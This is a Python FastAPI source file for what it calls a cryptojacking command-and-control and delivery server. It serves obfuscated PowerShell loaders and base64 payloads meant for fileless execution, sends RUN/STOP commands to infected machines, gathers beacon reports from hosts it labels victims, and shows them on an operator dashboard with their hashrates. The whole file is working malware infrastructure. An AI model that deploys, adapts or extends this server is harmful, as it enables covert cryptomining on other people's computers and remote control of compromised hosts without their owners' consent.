#!/usr/bin/env python3
"""
Cryptojack C2 + delivery server.
  GET /stage.ps1      obfuscated loader (no readable strings)
  GET /stage.b64      base64 payload for fileless IEX
  GET /poly.ps1       plaintext payload
  GET /cmd            command for the next beacon (STOP kills)
  POST /report        harvest beacons from victims
  GET /victims        operator dashboard (html)
  GET /api/victims    json
Serves from ./build by default; falls back to sibling build/ dir.
"""
import os, json, time, base64
from fastapi import FastAPI, Request
from fastapi.responses import PlainTextResponse, HTMLResponse, JSONResponse, FileResponse

HERE = os.path.dirname(os.path.abspath(__file__))
BUILD = os.path.join(HERE, 'build')
if not os.path.isdir(BUILD):
    BUILD = os.path.join(os.path.dirname(HERE), 'build')

STATE = os.path.join(HERE, 'state.json')
CMD_FILE = os.path.join(HERE, 'command.txt')

def load():
    if os.path.exists(STATE):
        try: return json.load(open(STATE))
        except: pass
    return {'victims': {}, 'events': []}

def save(s):
    json.dump(s, open(STATE, 'w'), indent=2)

app = FastAPI(title='cryptojack-c2')

def _f(name, media='text/plain'):
    p = os.path.join(BUILD, name)
    if not os.path.exists(p):
        return PlainTextResponse('missing build/%s' % name, status_code=404)
    return FileResponse(p, media_type=media)

@app.get('/stage.ps1')
def stage(): return _f('stage.ps1')

@app.get('/poly.ps1')
def poly(): return _f('poly.ps1')

@app.get('/stage.b64')
def b64(): return _f('stage.b64')

@app.get('/run.bat')
def bat(): return _f('run.bat')

@app.get('/cmd', response_class=PlainTextResponse)
def cmd():
    if os.path.exists(CMD_FILE):
        return open(CMD_FILE).read().strip()
    return 'RUN'

@app.post('/command')
async def set_command(req: Request):
    body = await req.body()
    txt = body.decode('utf-8', 'replace').strip() or 'RUN'
    open(CMD_FILE, 'w').write(txt)
    return {'ok': True, 'command': txt}

@app.post('/report')
async def report(req: Request):
    try:
        data = await req.json()
    except Exception:
        data = {'raw': (await req.body()).decode('utf-8', 'replace')}
    s = load()
    host = data.get('host') or (data.get('msg', '')[:40]) or 'unknown'
    s['victims'][host] = {'last': time.time(), 'data': data}
    s['events'].append({'t': time.time(), 'host': host, 'msg': str(data)[:400]})
    s['events'] = s['events'][-300:]
    save(s)
    return {'ok': True}

@app.get('/api/victims')
def api_victims():
    s = load()
    return JSONResponse({
        'count': len(s['victims']),
        'victims': [{'host': k, 'last_seen': v['last'], 'age': int(time.time() - v['last']), **v['data']}
                    for k, v in sorted(s['victims'].items(), key=lambda kv: -kv[1]['last'])],
        'events': s['events'][-40:],
        'command': (open(CMD_FILE).read().strip() if os.path.exists(CMD_FILE) else 'RUN'),
    })

@app.get('/victims', response_class=HTMLResponse)
def victims():
    return HTMLResponse("""<!doctype html><html><head><meta charset=utf-8>
<title>CRYPTOJACK C2</title><style>
body{background:#0a0a0a;color:#c9d1d9;font:13px/1.5 ui-monospace,Consolas,monospace;padding:28px}
h1{font-size:15px;letter-spacing:.18em;text-transform:uppercase;color:#7ee787;border-bottom:1px solid #21262d;padding-bottom:10px}
table{width:100%;border-collapse:collapse;margin-top:16px}
th{text-align:left;font-size:10px;letter-spacing:.14em;text-transform:uppercase;color:#6e7681;border-bottom:1px solid #21262d;padding:8px 10px}
td{padding:8px 10px;border-bottom:1px solid #161b22}
.ok{color:#7ee787}.warn{color:#d29922}.dead{color:#8b949e}
input,button{background:#161b22;border:1px solid #30363d;color:#c9d1d9;padding:7px 11px;font:inherit}
button{cursor:pointer}button:hover{border-color:#7ee787;color:#7ee787}
#cmd{width:240px}
</style></head><body>
<h1>cryptojack // c2 console</h1>
<div>broadcast command:
  <input id=cmd placeholder="RUN | STOP">
  <button onclick="setc()">send</button>
  <button onclick="setc('STOP')">kill all</button>
  <button onclick="setc('RUN')">resume</button>
</div>
<div id=out style="margin-top:22px">loading...</div>
<script>
async function setc(v){
  const c = v || document.getElementById('cmd').value || 'RUN';
  await fetch('/command',{method:'POST',body:c}); refresh();
}
async function refresh(){
  const r = await (await fetch('/api/victims')).json();
  let h = '<div>victims: <b class=ok>'+r.count+'</b> &nbsp; command: <b class=warn>'+r.command+'</b></div>';
  h += '<table><tr><th>host</th><th>age</th><th>hashrate</th><th>msg</th></tr>';
  for(const v of r.victims){
    const cls = v.age<120?'ok':(v.age<900?'warn':'dead');
    h += '<tr><td>'+v.host+'</td><td class='+cls+'>'+v.age+'s</td><td>'+(v.hash||'')+'</td><td>'+(v.msg||'').replace(/\\n/g,' | ')+'</td></tr>';
  }
  h += '</table><h1 style="margin-top:26px">events</h1><table><tr><th>time</th><th>host</th><th>msg</th></tr>';
  for(const e of r.events.reverse()){
    h += '<tr><td>'+new Date(e.t*1000).toLocaleTimeString()+'</td><td>'+e.host+'</td><td>'+e.msg.replace(/\\n/g,' | ')+'</td></tr>';
  }
  h += '</table>';
  document.getElementById('out').innerHTML = h;
}
refresh(); setInterval(refresh, 5000);
</script></body></html>""")

if __name__ == '__main__':
    import uvicorn
    uvicorn.run(app, host='0.0.0.0', port=8899, log_level='warning')
